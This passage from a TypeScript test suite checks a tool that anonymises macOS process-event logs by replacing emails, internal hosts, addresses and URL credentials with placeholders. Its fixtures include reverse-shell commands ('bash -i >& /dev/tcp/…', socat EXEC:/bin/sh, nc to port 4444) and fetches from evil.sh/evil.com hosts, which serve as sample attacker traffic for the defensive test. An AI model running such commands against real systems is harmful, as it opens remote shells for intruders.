    const r = runClean(['clean', '-o', '-', '-S', seedFile([['realname', ' Jane Doe '], ['user', 'jdoe ']])], { input });
    expect(r.status, r.stderr).toBe(0);
    expect(r.out).not.toMatch(/Jane|jdoe/);
    expect(parseKey(r.key).slice(0, 2).map(k => k.real)).toEqual(['Jane Doe', 'jdoe']);
  });

  test('an account has one placeholder whatever its case', () => {
    const input = [esCreate(zsh, { path: '/Users/jdoe/Documents/a.txt' }, 1), run(985, '/bin/echo', ['echo', 'JDOE', 'Jane DOE'], '/', 2)].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-', '-S', seedFile([['user', 'JDoe'], ['realname', 'Jane Doe'], ['realname', 'jane doe']])], { input });
    expect(r.status, r.stderr).toBe(0);
    expect(keyed(r.key, 'user')).toEqual(new Map([['JDoe', 'user1']]));
    expect(keyed(r.key, 'realname')).toEqual(new Map([['Jane Doe', 'Person 1']]));
    const ev = events(r.out);
    expect(ev[0]!.event.create.destination.existing_file.path).toMatch(/^\/Users\/user1\/Documents\/name\d+\.txt$/);
    expect(ev[1]!.event.exec.args).toEqual(['echo', 'user1', 'Person 1']);
  });

  test('placeholders already written are not cleaned again by an account of the same word', () => {
    const input = [
      run(930, '/usr/bin/osascript', ['osascript', '-e', 'display dialog "Hi Jane Doe" with hidden answer'], '/', 1),
      run(931, '/bin/echo', ['echo', 'Person', 'person@corp.example'], '/', 2),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-', '-S', seedFile([['user', 'person'], ['realname', 'Jane Doe']])], { input });
    expect(r.status, r.stderr).toBe(0);
    const args = events(r.out).map(e => e.event.exec.args as string[]);
    expect(args[0]![2]).toBe('display dialog "Hi Person 1" with hidden answer');
    // person@corp.example is an email (step 5); its placeholder is not cleaned again by the account person.
    expect(args[1]).toEqual(['echo', 'user1', 'person1@example.invalid']);
  });
});

// ---- emails, internal hosts and URLs ----------------------------------------------------------------------------
describe.skipIf(!fs.existsSync(JQ))('hosts', () => {
  const child = (pid: number): ReturnType<typeof esProc> => esProc({ pid, path: '/bin/zsh', platform: true, signingId: 'com.apple.zsh', ppid: 300 });
  const sysImage = (pid: number, p: string): ReturnType<typeof esProc> =>
    esProc({ pid, pidversion: pid + 2000, path: p, platform: true, signingId: `com.apple.${p.split('/').pop()!}`, ppid: 300 });
  const run = (pid: number, p: string, args: string[], cwd: string, seq: number, env: string[] = JDOE_ENV): string =>
    esExec(child(pid), sysImage(pid, p), { args, cwd, env, seq });
  const sameFindings = (raw: string, out: string): void => {
    expect(findingSignature(buildModel(lines(out)))).toEqual(findingSignature(buildModel(lines(raw))));
  };
  const seedFile = (rows: [string, string][]): string => {
    const f = path.join(tmpDir(), 'seeds.tsv');
    fs.writeFileSync(f, rows.map(([k, v]) => `${k}\t${v}\n`).join(''));
    return f;
  };
  const docs = '/Users/jdoe/Documents';

  test('emails become placeholders', () => {
    const input = [
      run(1100, '/usr/bin/git', ['git', 'config', 'user.email', 'jane.doe@acme.com'], '/', 1, [...JDOE_ENV, 'EMAIL=jane.doe@acme.com']),
      run(1101, '/bin/sh', ['sh', '-c', 'echo "mail Jane.Doe@Acme.com <bob+x@mail.example.org>" | tee /tmp/m.txt'], '/', 2),
      // Not emails: a retina image name, a curl upload, a package version.
      run(1102, '/bin/echo', ['echo', 'icon@2x.png', '@/usr/share/a.json', 'react@18.3.1'], '/', 3),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const ev = events(r.out);
    expect(ev[0]!.event.exec.args).toEqual(['git', 'config', 'user.email', 'person1@example.invalid']);
    expect(ev[0]!.event.exec.env).toContain('EMAIL=<redacted>');
    // An address has one placeholder whatever its case.
    expect(ev[1]!.event.exec.args[2]).toBe(`echo "mail person1@example.invalid <person2@example.invalid>" | tee /tmp/${keyed(r.key, 'name').get('m.txt')}`);
    expect(ev[2]!.event.exec.args).toEqual(['echo', 'icon@2x.png', '@/usr/share/a.json', 'react@18.3.1']);
    expect(keyed(r.key, 'email')).toEqual(new Map([['jane.doe@acme.com', 'person1@example.invalid'], ['bob+x@mail.example.org', 'person2@example.invalid']]));
    expect(r.summary['placeholders email']).toBe('2');
    expect(r.out).not.toMatch(/jane|bob\+x|acme/i);
    sameFindings(input, r.out);
  });

  test('internal hosts are cleaned anywhere', () => {
    const input = [
      run(1110, '/usr/bin/open', ['open', 'https://wiki.acme.com/x'], '/', 1),
      run(1111, '/usr/bin/ssh', ['ssh', 'build01.corp'], '/', 2),
      run(1112, '/usr/bin/git', ['git', 'clone', 'git@git.acme.com:team/repo.git'], '/', 3),
      run(1113, '/usr/bin/nc', ['nc', '10.0.0.5', '4444'], '/', 4, [...JDOE_ENV, 'HTTP_PROXY=http://proxy.lan:3128']),
      run(1114, '/bin/sh', ['sh', '-c', 'ping -c1 192.168.1.20 && ssh admin@nas.home.arpa uptime; ping6 fe80::1%en0; scp x deploy@buildbox:/srv/'], '/', 5),
      // A host seed with .local is one host; so is the same host in any case.
      run(1115, '/sbin/ping', ['ping', 'Janes-MacBook-Pro.local'], '/', 6),
      run(1116, '/usr/bin/ssh', ['ssh', 'jdoe@janes-macbook-pro.local', 'BUILD01.CORP'], '/', 7),
      run(1117, '/usr/bin/curl', ['curl', '-o', '/tmp/r', 'http://172.16.4.2:8080/r', 'https://[fd12:3456::1]/x'], '/', 8),
      run(1118, '/bin/sh', ['sh', '-c', 'bash -i >& /dev/tcp/10.0.0.5/4444 0>&1'], '/', 9),
      // Inside a path a host seed is replaced as a part; with .local after it, the whole is the host.
      esCreate(zsh, { path: '/Library/Caches/Janes-MacBook-Pro.local/x.db' }, 10),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-', '-D', 'acme.com', '-S', seedFile([['user', 'jdoe'], ['host', 'Janes-MacBook-Pro']])], { input });
    expect(r.status, r.stderr).toBe(0);
    const ev = events(r.out);
    const args = ev.filter(e => e.event.exec).map(e => e.event.exec.args as string[]);
    const h = keyed(r.key, 'host');
    expect(h.get('Janes-MacBook-Pro')).toBe('host1.internal.invalid');
    expect(args[0]).toEqual(['open', `https://${h.get('wiki.acme.com')}/${keyed(r.key, 'name').get('x')}`]);
    expect(args[1]).toEqual(['ssh', h.get('build01.corp')]);
    // git's scp form: the path is cleaned as the same remote's URL path would be.
    expect(args[2]![2]).toBe(`git@${h.get('git.acme.com')}:${keyed(r.key, 'name').get('team')}/${keyed(r.key, 'name').get('repo.git')}`);
    expect(args[3]).toEqual(['nc', h.get('10.0.0.5'), '4444']);
    expect(ev[3]!.event.exec.env).toContain('HTTP_PROXY=<redacted>');
    expect(args[4]![2]).toBe(`ping -c1 ${h.get('192.168.1.20')} && ssh admin@${h.get('nas.home.arpa')} uptime; ping6 ${h.get('fe80::1')}%en0; scp x deploy@${h.get('buildbox')}:/srv/`);
    expect(args[5]).toEqual(['ping', 'host1.internal.invalid']);
    expect(args[6]).toEqual(['ssh', 'user1@host1.internal.invalid', h.get('build01.corp')]);
    const n = keyed(r.key, 'name');
    expect(args[7]).toEqual(['curl', '-o', `/tmp/${n.get('r')}`, `http://${h.get('172.16.4.2')}:8080/${n.get('r')}`, `https://${h.get('fd12:3456::1')}/${n.get('x')}`]);
    expect(args[8]![2]).toBe(`bash -i >& /dev/tcp/${h.get('10.0.0.5')}/4444 0>&1`);
    expect(ev[9]!.event.create.destination.existing_file.path).toBe('/Library/Caches/host1.internal.invalid/x.db');
    for (const v of h.values()) expect(v).toMatch(/^host\d+\.internal\.invalid$/);
    expect(r.out).not.toMatch(/acme|build01|corp\b|10\.0\.0\.5|proxy\.lan|192\.168|nas\.home|fe80|buildbox|janes|172\.16|fd12/i);
    sameFindings(input, r.out);
  });

  test('public hosts stay, their URLs are cleaned', () => {
    const url = 'https://user:pw@evil.example.net/drop/Board.pdf?id=42&t=x';
    const input = [
      run(1120, '/usr/bin/curl', ['curl', '-o', '/tmp/p', url], '/', 1),
      run(1121, '/bin/sh', ['sh', '-c', `curl -o /tmp/q "${url}#frag" | tee /tmp/log`], '/', 2),
      // Not hosts: kept paths with a version that looks like an address, perl's ::, a public address.
      run(1122, '/usr/bin/perl', ['perl', '-MFile::Basename', '-e', 'print 1'], '/', 3),
      esCreate(zsh, { path: '/Library/Frameworks/X.framework/Versions/10.0.0/X' }, 4),
      run(1123, '/sbin/ping', ['ping', '8.8.8.8'], '/', 5),
      run(1124, '/usr/bin/curl', ['curl', '-A', 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) Chrome/110.0.0.0', '-o', '/dev/null', 'evil.example.net'], '/', 6),
      run(1125, '/bin/sh', ['sh', '-c', 'date +%H:%M:%S; echo 10:30:00 110.0.0.1 1.10.0.0.5'], '/', 7),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const ev = events(r.out);
    const n = keyed(r.key, 'name');
    const d = keyed(r.key, 'data');
    const cleaned = `https://evil.example.net/${n.get('drop')}/${n.get('Board.pdf')}?id=${d.get('42')}&t=${d.get('x')}`;
    expect(n.get('Board.pdf')).toMatch(/^name\d+\.pdf$/);
    expect(ev[0]!.event.exec.args).toEqual(['curl', '-o', `/tmp/${n.get('p')}`, cleaned]);
    expect(ev[1]!.event.exec.args[2]).toBe(`curl -o /tmp/${n.get('q')} "${cleaned}#${d.get('frag')}" | tee /tmp/${n.get('log')}`);
    expect(ev[2]!.event.exec.args).toEqual(['perl', '-MFile::Basename', '-e', 'print 1']);
    expect(ev[3]!.event.create.destination.existing_file.path).toBe('/Library/Frameworks/X.framework/Versions/10.0.0/X');
    expect(ev[4]!.event.exec.args).toEqual(['ping', '8.8.8.8']);
    expect(ev[5]!.event.exec.args).toEqual(['curl', '-A', 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) Chrome/110.0.0.0', '-o', '/dev/null', 'evil.example.net']);
    expect(ev[6]!.event.exec.args[2]).toBe('date +%H:%M:%S; echo 10:30:00 110.0.0.1 1.10.0.0.5');
    expect(r.out).not.toMatch(/user:pw|Board|drop/);
    // The user info is a credential: removed and counted, never in the key.
    expect(r.summary['redacted']).toBe('2');
    expect(r.key).not.toMatch(/user:pw|"pw"/);
    expect(r.summary['placeholders host']).toBe('0');
    sameFindings(input, r.out);
  });

  test('a host in a URL position stays a host: before relative names, and the same in a shell and its child', () => {
    const input = [
      esCreate(zsh, { path: `${docs}/acme/notes.txt` }, 1),
      // Under a home cwd, a curl or wget argument is a URL; bash's is a file.
      run(1130, '/usr/bin/curl', ['curl', 'evil.sh'], docs, 2),
      run(1131, '/usr/local/bin/wget', ['wget', 'evil.sh/a'], docs, 3),
      run(1132, '/bin/bash', ['bash', 'evil.sh'], docs, 4),
      // A single-label host in a URL position is an internal host, in the shell code and in the child it runs.
      run(1133, '/bin/sh', ['sh', '-c', 'wget intranet/a.sh'], docs, 5),
      run(1134, '/usr/local/bin/wget', ['wget', 'intranet/a.sh'], docs, 6),
      // acme is a folder name too; before :8080 in a URL it is a host.
      run(1135, '/usr/bin/curl', ['curl', 'acme:8080/p'], docs, 7),
      run(1136, '/bin/sh', ['sh', '-c', 'curl -s acme:8080/p -o out.txt'], docs, 8),
      run(1137, '/usr/local/bin/wget', ['wget', 'localhost:8080/x'], docs, 9),
      // A file name where a URL would be is still a file name: no top-level domain is called pdf.
      run(1138, '/usr/bin/curl', ['curl', 'Board.pdf'], docs, 10),
      run(1139, '/usr/local/bin/wget', ['wget', 'Merger.pdf', 'Deal.txt/x'], docs, 11),
    ].join('\n') + '\n';
    for (const stdin of [false, true]) {
      const r = runClean(stdin ? ['clean', '-i', '-', '-o', '-'] : ['clean', '-o', '-'], { input });
      expect(r.status, r.stderr).toBe(0);
      const args = events(r.out).filter(e => e.event.exec).map(e => e.event.exec.args as string[]);
      const n = keyed(r.key, 'name');
      const h = keyed(r.key, 'host');
      expect(args[0]).toEqual(['curl', 'evil.sh']);
      expect(args[1]).toEqual(['wget', `evil.sh/${n.get('a')}`]);
      expect(args[2]).toEqual(['bash', n.get('evil.sh')]);
      expect(n.get('evil.sh')).toMatch(/^name\d+\.sh$/);
      const intranet = `${h.get('intranet')}/${n.get('a.sh')}`;
      expect(args[3]).toEqual(['sh', '-c', `wget ${intranet}`]);
      expect(args[4]).toEqual(['wget', intranet]);
      expect(n.has('intranet')).toBe(false);
      expect(args[5]).toEqual(['curl', `${h.get('acme')}:8080/${n.get('p')}`]);
      expect(args[6]![2]).toBe(`curl -s ${h.get('acme')}:8080/${n.get('p')} -o ${n.get('out.txt')}`);
      expect(h.get('acme')).toMatch(/^host\d+\.internal\.invalid$/);
      expect(n.get('acme')).toMatch(/^name\d+$/);
      expect(args[7]).toEqual(['wget', `localhost:8080/${n.get('x')}`]);
      expect(args[8]).toEqual(['curl', n.get('Board.pdf')]);
      expect(args[9]).toEqual(['wget', n.get('Merger.pdf'), `${n.get('Deal.txt')}/${n.get('x')}`]);
      expect(r.out).not.toMatch(/Board|Merger|Deal/);
      sameFindings(input, r.out);
    }
  });

  test('a host or address met again, in later events, a loaded key or another case, keeps its placeholder', () => {
    const proxy = 'http://bob:secret@Proxy.LAN:3128';
    const input = [
      run(1140, '/bin/echo', ['echo', proxy, 'Jane.Doe@acme.com'], '/', 1),
      run(1141, '/bin/echo', ['echo', proxy, 'Jane.Doe@acme.com'], '/', 2),
      run(1142, '/usr/bin/ssh', ['ssh', 'proxy.lan'], '/', 3),
    ].join('\n') + '\n';
    const key = path.join(tmpDir(), 'shared.key.tsv');
    const first = runClean(['clean', '-o', '-', '-k', key], { input });
    expect(first.status, first.stderr).toBe(0);
    const ev = events(first.out);
    expect(ev[0]!.event.exec.args).toEqual(['echo', 'http://host1.internal.invalid:3128', 'person1@example.invalid']);
    expect(ev[1]!.event.exec.args).toEqual(ev[0]!.event.exec.args);
    expect(ev[2]!.event.exec.args).toEqual(['ssh', 'host1.internal.invalid']);
    // Each user info removed is counted, in every event it is in.
    expect(first.summary['redacted']).toBe('2');
    expect(parseKey(first.key).filter(k => k.kind === 'host' || k.kind === 'email').map(k => k.placeholder))
      .toEqual(['host1.internal.invalid', 'person1@example.invalid']);
    const again = run(1143, '/usr/bin/ssh', ['ssh', 'PROXY.lan', 'echo jane.doe@ACME.com'], '/', 1) + '\n';
    const second = runClean(['clean', '-o', '-', '-k', key], { input: again });
    expect(second.status, second.stderr).toBe(0);
    expect(events(second.out)[0]!.event.exec.args).toEqual(['ssh', 'host1.internal.invalid', 'echo person1@example.invalid']);
    expect(second.summary['placeholders host']).toBe('0');
    expect(second.summary['placeholders email']).toBe('0');
  });

  test('emails under a country domain, addresses after a colon, and URL arguments in shell code are cleaned like elsewhere', () => {
    const input = [
      run(1150, '/bin/echo', ['echo', 'jan.kowalski@firma.pl', 'jane.doe@acme.com:hunter2'], '/', 1, [...JDOE_ENV, 'EMAIL=jan.kowalski@firma.pl']),
      run(1151, '/usr/bin/ssh', ['ssh', '-L', '8080:10.0.0.5:80', 'jump'], '/', 2),
      run(1152, '/usr/bin/socat', ['socat', 'TCP:10.0.0.6:4444', 'EXEC:/bin/sh'], '/', 3),
      run(1153, '/usr/bin/curl', ['curl', '--resolve', 'h:443:10.0.0.7', '-o', '/dev/null', 'https://h/'], '/', 4),
      run(1154, '/usr/local/bin/mysql', ['mysql', '-h10.0.0.8'], '/', 5),
      // Only an ssh host, or a host: form in an ssh-family or git command, is a login; an address after it is an email.
      run(1155, '/bin/sh', ['sh', '-c', 'ssh -p 22 admin@buildbox mail jane.doe@acme.com; scp f deploy@buildbox:/srv/; git clone git@git.example.com:team/r.git'], '/', 6),
      // A URL argument in shell code under a home cwd is the same as in the child that runs it.
      run(1156, '/bin/sh', ['sh', '-c', 'curl evil.sh; wget evil.sh/a; curl evil.com/tmp/b'], docs, 7),
      run(1157, '/usr/bin/curl', ['curl', 'evil.sh'], docs, 8),
      run(1158, '/usr/local/bin/wget', ['wget', 'evil.sh/a'], docs, 9),
      run(1159, '/usr/bin/curl', ['curl', 'evil.com/tmp/b'], docs, 10),
      // Shell code inside a quoted string: do shell script, a nested sh -c.
      run(1160, '/usr/bin/osascript', ['osascript', '-e', 'do shell script "curl intranet/a.sh -o /tmp/x"'], '/', 11),
      run(1161, '/bin/sh', ['sh', '-c', "sudo sh -c 'curl evil.sh; wget intranet/c' && curl evil.sh/d"], docs, 12),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const ev = events(r.out);
    const args = ev.map(e => e.event.exec.args as string[]);
    const h = keyed(r.key, 'host');
    const n = keyed(r.key, 'name');
    expect(args[0]).toEqual(['echo', 'person1@example.invalid', 'person2@example.invalid:hunter2']);
    expect(ev[0]!.event.exec.env).toContain('EMAIL=<redacted>');
    expect(args[1]).toEqual(['ssh', '-L', `8080:${h.get('10.0.0.5')}:80`, h.get('jump')]);
    expect(args[2]).toEqual(['socat', `TCP:${h.get('10.0.0.6')}:4444`, 'EXEC:/bin/sh']);
    expect(args[3]).toEqual(['curl', '--resolve', `h:443:${h.get('10.0.0.7')}`, '-o', '/dev/null', `https://${h.get('h')}/`]);
    expect(args[4]).toEqual(['mysql', `-h${h.get('10.0.0.8')}`]);
    expect(args[5]![2]).toBe(`ssh -p 22 admin@${h.get('buildbox')} mail person2@example.invalid; scp f deploy@${h.get('buildbox')}:/srv/; git clone git@git.example.com:${n.get('team')}/${n.get('r.git')}`);
    expect(args[6]![2]).toBe(`curl evil.sh; wget evil.sh/${n.get('a')}; curl evil.com/tmp/${n.get('b')}`);
    expect(args.slice(7, 10)).toEqual([['curl', 'evil.sh'], ['wget', `evil.sh/${n.get('a')}`], ['curl', `evil.com/tmp/${n.get('b')}`]]);
    expect(args[10]![2]).toBe(`do shell script "curl ${h.get('intranet')}/${n.get('a.sh')} -o /tmp/${n.get('x')}"`);
    expect(args[11]![2]).toBe(`sudo sh -c 'curl evil.sh; wget ${h.get('intranet')}/${n.get('c')}' && curl evil.sh/${n.get('d')}`);
    expect(n.has('evil.sh')).toBe(false);
    // No placeholder is cleaned a second time.
    for (const k of parseKey(r.key)) expect(k.real, k.placeholder).not.toMatch(/^(?:name|host|data)\d+|internal\.invalid|example\.invalid/);
    expect(r.out).not.toMatch(/kowalski|firma|jane|acme|10\.0\.0|intranet/);
    sameFindings(input, r.out);
  });

  test('a URL argument behind a wrapper with option values is read like the child that runs it', () => {
    const input = [
      run(1170, '/bin/sh', ['sh', '-c', 'sudo -u root wget intranet/a.sh; env -u FOO -C /tmp curl evil.sh/b; nice -n 5 wget intranet/c; timeout -s KILL 30 curl evil.sh/d; xargs -n 1 -P 2 curl evil.sh/e'], docs, 1),
      run(1171, '/usr/local/bin/wget', ['wget', 'intranet/a.sh'], docs, 2),
      run(1172, '/bin/sh', ['sh', '-c', 'sudo -u deploy ssh admin@buildbox uptime'], '/', 3),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const args = events(r.out).map(e => e.event.exec.args as string[]);
    const h = keyed(r.key, 'host');
    const n = keyed(r.key, 'name');
    expect(args[0]![2]).toBe(`sudo -u root wget ${h.get('intranet')}/${n.get('a.sh')}; env -u FOO -C /tmp curl evil.sh/${n.get('b')}; `
      + `nice -n 5 wget ${h.get('intranet')}/${n.get('c')}; timeout -s KILL 30 curl evil.sh/${n.get('d')}; xargs -n 1 -P 2 curl evil.sh/${n.get('e')}`);
    expect(args[1]).toEqual(['wget', `${h.get('intranet')}/${n.get('a.sh')}`]);
    expect(args[2]![2]).toBe(`sudo -u deploy ssh admin@${h.get('buildbox')} uptime`);
    expect(n.has('intranet')).toBe(false);
    sameFindings(input, r.out);
  });

  test('internal names in any case are cleaned', () => {
    const input = [
      run(1180, '/bin/sh', ['sh', '-c', 'ping wiki.ACME.com; ping Build01.CoRp'], '/', 1, [...JDOE_ENV, 'WIKI=Wiki.AcMe.com']),
      run(1181, '/bin/echo', ['echo', 'NAS.Home.Arpa', 'printer.LoCaL'], '/', 2),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-', '-D', 'acme.com'], { input });
    expect(r.status, r.stderr).toBe(0);
    const ev = events(r.out);
    // One host has one placeholder whatever its case; the key holds it as first written.
    const lower = new Map([...keyed(r.key, 'host')].map(([k, v]) => [k.toLowerCase(), v]));
    const h = { get: (k: string): string | undefined => lower.get(k.toLowerCase()) };
    expect(keyed(r.key, 'host').size).toBe(4);
    expect(ev[0]!.event.exec.args[2]).toBe(`ping ${h.get('wiki.ACME.com')}; ping ${h.get('Build01.CoRp')}`);
    expect(ev[0]!.event.exec.env).toContain('WIKI=<redacted>');
    expect(ev[1]!.event.exec.args).toEqual(['echo', h.get('NAS.Home.Arpa'), h.get('printer.LoCaL')]);
    expect(r.out).not.toMatch(/acme|build01|nas\.|printer/i);
  });

  test('a host that has a placeholder is replaced wherever it stands as a word', () => {
    const input = [
      run(1190, '/usr/bin/ssh', ['ssh', 'buildbox'], '/', 1),
      run(1191, '/sbin/ping', ['ping', 'buildbox'], '/', 2),
      run(1192, '/bin/echo', ['echo', 'buildbox', 'deploy to buildbox now'], '/', 3),
      run(1193, '/usr/bin/scp', ['scp', 'f', 'buildbox:/srv/'], '/', 4),
      run(1194, '/bin/sh', ['sh', '-c', 'ping -c1 buildbox && rsync -a x buildbox:/srv/'], '/Users/jdoe/Documents', 5),
      // A short or common word is not replaced outside a host position.
      run(1195, '/usr/bin/ssh', ['ssh', 'work'], '/', 6),
      run(1196, '/bin/echo', ['echo', 'work'], '/', 7),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const args = events(r.out).map(e => e.event.exec.args as string[]);
    const h = keyed(r.key, 'host');
    const b = h.get('buildbox');
    expect(b).toMatch(/^host\d+\.internal\.invalid$/);
    expect(args.slice(0, 5)).toEqual([['ssh', b], ['ping', b], ['echo', b, `deploy to ${b} now`], ['scp', 'f', `${b}:/srv/`],
      ['sh', '-c', `ping -c1 ${b} && rsync -a x ${b}:/srv/`]]);
    expect(args.slice(5)).toEqual([['ssh', h.get('work')], ['echo', 'work']]);
    sameFindings(input, r.out);
  });

  // An email, host or address inside a path is the path step's: cleaned places give a name that is one its own
  // placeholder and any other name a name placeholder; kept places replace them inside the name. Field and argument agree.
  test('emails, hosts and addresses inside paths get the same placeholder in every field, and no key row holds a placeholder', () => {
    const mail = '/Users/jdoe/Library/Mail/V10/IMAP-jane.doe@acme.com/x.emlx';
    const input = [
      run(1210, '/bin/echo', ['echo', 'jane.doe@acme.com', 'wiki.acme.corp'], '/', 1),
      esCreate(zsh, { path: '/Library/Application Support/Vendor/jane.doe@acme.com/db' }, 2),
      esCreate(zsh, { path: '/Library/Preferences/wiki.acme.corp.plist' }, 3),
      esCreate(zsh, { path: mail }, 4),
      run(1211, '/bin/ls', ['ls', mail], '/', 5),
      esCreate(zsh, { path: '/Users/jdoe/backup-10.0.0.5/x' }, 6),
      run(1212, '/bin/ls', ['ls', '/Users/jdoe/backup-10.0.0.5/x'], '/', 7),
      run(1213, '/bin/sh', ['sh', '-c', 'cat /Library/Preferences/wiki.acme.corp.plist /Users/jdoe/backup-10.0.0.5/x'], '/', 8),
      esCreate(zsh, { path: '/Users/jdoe/Documents/10.0.0.9/notes.txt' }, 9),
    ].join('\n') + '\n';
    for (const stdin of [false, true]) {
      const r = runClean(stdin ? ['clean', '-i', '-', '-o', '-', '-D', 'acme.com'] : ['clean', '-o', '-', '-D', 'acme.com'], { input });
      expect(r.status, r.stderr).toBe(0);
      const ev = events(r.out);
      const h = keyed(r.key, 'host');
      const n = keyed(r.key, 'name');
      const created = ev.filter(e => e.event.create).map(e => e.event.create.destination.existing_file.path as string);
      const args = ev.filter(e => e.event.exec).map(e => e.event.exec.args as string[]);
      expect(args[0]).toEqual(['echo', 'person1@example.invalid', h.get('wiki.acme.corp')]);
      expect(created[0]).toBe('/Library/Application Support/Vendor/person1@example.invalid/db');
      expect(created[1]).toBe(`/Library/Preferences/${h.get('wiki.acme.corp')}.plist`);
      // The host step reads IMAP-jane.doe@acme.com as an address (AT_RE), in the field and in the argument alike.
      const mailOut = `/Users/user1/Library/Mail/${n.get('V10')}/${keyed(r.key, 'email').get('IMAP-jane.doe@acme.com')}/${n.get('x.emlx')}`;
      expect(created[2]).toBe(mailOut);
      expect(args[1]).toEqual(['ls', mailOut]);
      // The address keeps its host placeholder inside the name, and what is around it gets a name placeholder.
      const backup = `/Users/user1/${n.get('backup')}-${h.get('10.0.0.5')}/${n.get('x')}`;
      expect(created[3]).toBe(backup);
      expect(args[2]).toEqual(['ls', backup]);
      expect(args[3]![2]).toBe(`cat /Library/Preferences/${h.get('wiki.acme.corp')}.plist ${backup}`);
      expect(created[4]).toBe(`/Users/user1/Documents/${h.get('10.0.0.9')}/${n.get('notes.txt')}`);
      for (const k of parseKey(r.key)) expect(k.real, k.placeholder).not.toMatch(/(?:name|host|data|user)\d+|internal\.invalid|example\.invalid/);
      expect(r.out).not.toMatch(/jane|acme|10\.0\.0/);
    }
  });

  // Task 6 review round 1, I5: a URL behind caffeinate or arch in shell code is read like the child that gets it.
  test('a URL behind caffeinate or arch in shell code is read like the child\'s', () => {
    const input = [
      run(1270, '/bin/sh', ['sh', '-c', 'arch -arm64 curl -o out.txt evil.sh/a.sh; caffeinate -i wget intranet/b.sh'], docs, 1),
      run(1271, '/usr/bin/curl', ['curl', '-o', 'out.txt', 'evil.sh/a.sh'], docs, 2),
      run(1272, '/usr/local/bin/wget', ['wget', 'intranet/b.sh'], docs, 3),
    ].join('\n') + '\n';
    for (const stdin of [false, true]) {
      const r = runClean(stdin ? ['clean', '-i', '-', '-o', '-'] : ['clean', '-o', '-'], { input });
      expect(r.status, r.stderr).toBe(0);
      const args = events(r.out).map(e => e.event.exec.args as string[]);
      expect(args[0]![2]).toBe(`arch -arm64 curl -o ${args[1]![2]} ${args[1]![3]}; caffeinate -i wget ${args[2]![1]}`);
      expect(args[1]![3]).toMatch(/^evil\.sh\/name\d+\.sh$/);
      expect(args[2]![1]).toMatch(/^host\d+\.internal\.invalid\/name\d+\.sh$/);
      sameFindings(input, r.out);
    }
  });

  test('user info with a / in its password is removed whole, never in the key', () => {
    const input = [
      run(1220, '/usr/bin/curl', ['curl', '-o', '/dev/null', 'https://bob:p/w0rd@evil.example.net/x'], '/', 1),
      // Not user info: an @ in the path, a port.
      run(1221, '/usr/bin/curl', ['curl', '-o', '/dev/null', 'https://evil.example.net:8443/a/@team'], '/', 2),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const n = keyed(r.key, 'name');
    const args = events(r.out).map(e => e.event.exec.args as string[]);
    expect(args[0]).toEqual(['curl', '-o', '/dev/null', `https://evil.example.net/${n.get('x')}`]);
    expect(args[1]).toEqual(['curl', '-o', '/dev/null', `https://evil.example.net:8443/${n.get('a')}/${n.get('@team')}`]);
    expect(r.summary['redacted']).toBe('1');
    expect(r.key).not.toMatch(/bob|w0rd|"p"/);
    expect(r.out).not.toMatch(/bob|w0rd/);
  });

  // Round 2, N1: a host or email in a relative word, after a / or before one, is the host step's: nothing else would
  // clean it. The same text in a field, an argument and shell code gives the same placeholders.
  test('internal hosts and emails in relative words are cleaned, in arguments and in shell code', () => {
    const input = [
      run(1230, '/usr/local/bin/docker', ['docker', 'pull', 'registry.acme.corp/team/img:latest'], '/', 1),
      run(1231, '/bin/sh', ['sh', '-c', 'docker pull registry.acme.corp/team/img:latest; echo wiki.acme.corp/x'], '/', 2),
      run(1232, '/bin/echo', ['echo', 'x/jane.doe@acme.com'], '/', 3),
      run(1233, '/bin/sh', ['sh', '-c', 'echo x/jane.doe@acme.com'], '/', 4),
      run(1234, '/usr/local/bin/docker', ['docker', 'pull', 'registry.acme.corp/team/img:latest'], '/Users/jdoe/Documents', 5),
    ].join('\n') + '\n';
    for (const stdin of [false, true]) {
      const r = runClean(stdin ? ['clean', '-i', '-', '-o', '-', '-D', 'acme.com'] : ['clean', '-o', '-', '-D', 'acme.com'], { input });
      expect(r.status, r.stderr).toBe(0);
      const args = events(r.out).map(e => e.event.exec.args as string[]);
      const h = keyed(r.key, 'host');
      const reg = `${h.get('registry.acme.corp')}/team/img:latest`;
      expect(args[0]).toEqual(['docker', 'pull', reg]);
      expect(args[1]![2]).toBe(`docker pull ${reg}; echo ${h.get('wiki.acme.corp')}/x`);
      expect(args[2]).toEqual(['echo', 'x/person1@example.invalid']);
      expect(args[3]![2]).toBe('echo x/person1@example.invalid');
      expect(args[4]).toEqual(['docker', 'pull', reg]);
      for (const k of parseKey(r.key)) expect(k.real, k.placeholder).not.toMatch(/(?:name|host|data|user)\d+|internal\.invalid|example\.invalid/);
      expect(r.out).not.toMatch(/acme|jane/);
      sameFindings(input, r.out);
    }
  });

  // Round 2, N2 and S3: emails and internal hosts in system-prefix paths (/usr, /System …), as fields, arguments and
  // in shell code.
  test('emails and internal hosts in system paths are cleaned in every field', () => {
    const paths = ['/usr/local/var/log/nginx/wiki.acme.corp.log', '/System/Library/x/wiki.acme.corp', '/usr/local/etc/jane.doe@acme.com/x'];
    const input = [
      run(1240, '/bin/echo', ['echo', 'jane.doe@acme.com'], '/', 1),
      ...paths.map((p, i) => esCreate(zsh, { path: p }, i + 2)),
      ...paths.map((p, i) => run(1241 + i, '/usr/bin/tail', ['tail', p], '/', i + 10)),
      run(1250, '/bin/sh', ['sh', '-c', `tail ${paths.join(' ')}`], '/', 20),
    ].join('\n') + '\n';
    for (const stdin of [false, true]) {
